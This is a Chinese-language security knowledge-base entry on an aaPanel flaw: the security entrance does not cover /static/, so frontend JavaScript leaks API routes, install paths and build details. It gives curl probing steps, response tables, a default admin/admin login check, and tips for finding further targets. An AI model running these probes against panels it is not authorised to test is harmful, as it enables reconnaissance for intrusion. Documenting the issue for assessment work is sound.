# aaPanel 安全入口未覆盖 /static/：匿名读面板前端与全部 API 路由表

## 1. 适用面

aaPanel（宝塔面板**国际版**，非 1Panel、非宝塔国内版）启用「安全入口 (security entrance)」后：

- 业务路径（`/`、`/login`、`/ajax`、`/config`、随机串）被入口中间件统一改写成同一个 404；
- 但 `/static/` 前缀没被入口覆盖，面板前端 JS/CSS/图片匿名可读。

零账号、零 Cookie、零口令。测绘价值大于直接危害：拿到的是**面板自身的路由表与安装路径**，是后续找 entrance 路径、做口令审计、匹配 CVE 的前置情报。

## 2. 前置条件

- 面板端口公网可达（本例 HTTPS 非标端口；面板证书常与 IP/域名不匹配）
- `curl -k` 必加
- **必须 `--noproxy '*'` 直连**：该族走平台 mitm/本地代理常见 TLS EOF，会把阳性判成阴性
- 零 Cookie / 零 Authorization / 零口令，全程只读 GET
- 串行 ≥1s，不要并发（入口层对突发可能有其它行为）

## 3. 三步定性

### ① 先锚死「入口层在位」

```bash
B='https://<panel_ip>:<port>'
for p in / /login /zq7v2k9x /ajax?action=get_version /config?action=get_config; do
  printf '%-30s ' "$p"
  curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$B$p"
done
# 再取一次正文 md5，确认是同一份错误页
curl -sS -k --noproxy '*' "$B/" | md5sum
curl -sS -k --noproxy '*' "$B/zq7v2k9x" | md5sum
```

判据：根路径与随机串**状态码 + 字节数 + md5 三者全同**（本例 404 / 138B / `7389d931c86b…`）⇒ 入口层把业务路径统一改写，而不是站点真的没有这些文件。

> 唯一允许的差异点：`GET /login?dologin=True` → `302 / 199B / Location: /login`（后端 login 路由存在，被入口门挡回）。看到这个 302 说明面板确实在，不要误判为「整站空壳」。

### ② 打 /static/

```bash
for p in /static/js/public.js /static/vite/js/app.js /static/vite/js/vendor.js \
         /static/vite/js/index.js /static/js/site.js /static/js/database.js \
         /static/favicon.ico /static/images/logo.png; do
  printf '%-32s ' "$p"
  curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$B$p"
done
```

凡返回 `200` 且字节数远大于 404 基线的，即为**未被 entrance 覆盖**。

### ③ 取情报

```bash
# 产品自证 + 内网绝对路径
curl -sS -k --noproxy '*' "$B/static/js/public.js" \
  | grep -oE '(aapanel|BTPanel|/www/server/panel[^"'"'"']*)' | sort -u

# 完整 API 路由表 + 临时登录路由
curl -sS -k --noproxy '*' "$B/static/vite/js/app.js" \
  | grep -oE '/ajax\?action=[A-Za-z0-9_]+|/v2/virtual/[A-Za-z0-9_./-]+|apsess_[A-Za-z0-9_]+' | sort -u

# 版本 / 构建时间
curl -sS -k --noproxy '*' "$B/static/vite/js/index.js" | head -c 300

# 测绘反查指纹
curl -sS -k --noproxy '*' "$B/static/favicon.ico" -o fav.ico && mmh3sum fav.ico
```

## 4. 实测阳性面（对照表）

| 路径 | 响应 | 内容证据 |
|---|---|---|
| `/static/js/public.js` | 200 / 236679B | `'/www/server/panel/BTPanel/static/ace/ace.editor.config.json'`、`'Log in to aaPanel account'`、`'support@aapanel.com'`、`'bt.cn/bbs'` |
| `/static/vite/js/app.js` | 200 / 214287B；`Last-Modified: Sat, 10 Oct 2026 01:39:06 GMT`；`etag "6ac9973a-3450f"` | 34 处 `/ajax?action=`、75 处 `/site`、69 处 `/database`、69 处 `/btdocker`、61 处 `/config`，另有 `/v2/virtual/*.json`、`/apsess_<token>` |
| `/static/vite/js/vendor.js` | 200 / 218141B | 依赖库 |
| `/static/vite/js/index.js` | 200 / 2184B | `version="1791538283700"` → 2026-10-09T09:31:23Z |
| `/static/js/site.js` | 200 / 469688B | 站点管理前端 |
| `/static/js/database.js` | 200 / 105478B | 数据库管理前端 |
| `/static/favicon.ico` | 200 / 1364B | mmh3 = 2019909192 |
| `/static/images/logo.png` | 200 / 3199B | PNG 103x37 |

## 5. 阴性对照（证明是「旁路」而不是「整站不设防」）

| 路径 | 响应 |
|---|---|
| `/` | 404 / 138B / md5 `7389d931c86b…` |
| `/login` | 404 / 138B / 同 md5 |
| `POST /login`（JSON `{"username":"admin","password":"admin"}`） | 404 / 138B / 同 md5 |
| `/ajax?action=get_version` | 404 / 138B |
| `/config?action=get_config` | 404 / 138B |
| `/v2/virtual/get_account_list.json` | 404 / 138B |
| `/apsess_abc123` | 404 / 138B |
| `/zq7v2k9x`（随机基线） | 404 / 138B |
| `/login?dologin=True` | 302 / 199B / `Location: /login`（唯一差异） |

## 6. 证伪条件

以下任一条成立即本条不成立：

1. `/static/js/public.js` 也返回与随机串相同的 `404/138B`（说明静态目录也被 entrance 覆盖）；
2. `public.js` / `app.js` 正文不含 aaPanel 面板路径与 `/ajax?action` 路由表（可能是别的产品、或改版后路径变了）。

实测两条均反向成立。

## 7. 影响边界与定级（low）

- **未取得**：entrance 路径、登录页、任何会话或口令；业务 API 仍全部被入口层拦成 404/138B。
- **取得**：面板默认安装绝对路径 `/www/server/panel/BTPanel/`（证明装在默认路径，若后续有任意文件读/目录穿越可直接对位）、可打 action 全名单、插件与构建时间、favicon mmh3（测绘平台反查同款实例）。
- 与 1Panel 的同类面（kb#8、kb#129）区别：产品不同、拦截页字节数不同（aaPanel 本例 138B）、静态前缀为 `/static/`（1Panel 是 `/assets/`）。三者不要混用判据。
- 与宝塔国内版（kb#27472、kb#28696）区别：aaPanel 用 `support@aapanel.com` / `Log in to aaPanel account` 自证；国内宝塔用 `宝塔面板/堡塔` 与 `:8888` 常见。

## 8. 失败原因速查

| 现象 | 原因 / 处理 |
|---|---|
| 全部 000 / TLS handshake 失败 | 走了代理；`--noproxy '*'` 直连，`-k` 忽略证书 |
| `/static/...` 也 404 且同 md5 | 该实例的 entrance 覆盖了静态前缀（版本/配置差异），本条不适用 |
| 200 但正文是登录页 HTML | 打到了未被入口保护的另一个 vhost/端口，或已拿到 entrance；换回主入口复核 |
| 200 但字节数很小（几百） | 可能是自定义 404 页，不是静态件；比对 md5 与基线 |
| favicon 不是 1364B / mmh3 不同 | 版本不同，仍可用；以正文自证字符串为准 |
| 只有 `index.js` 能读、其它 404 | 前端被拆包/改版，按实际 chunk 清单重新枚举 `/static/` 目录线索 |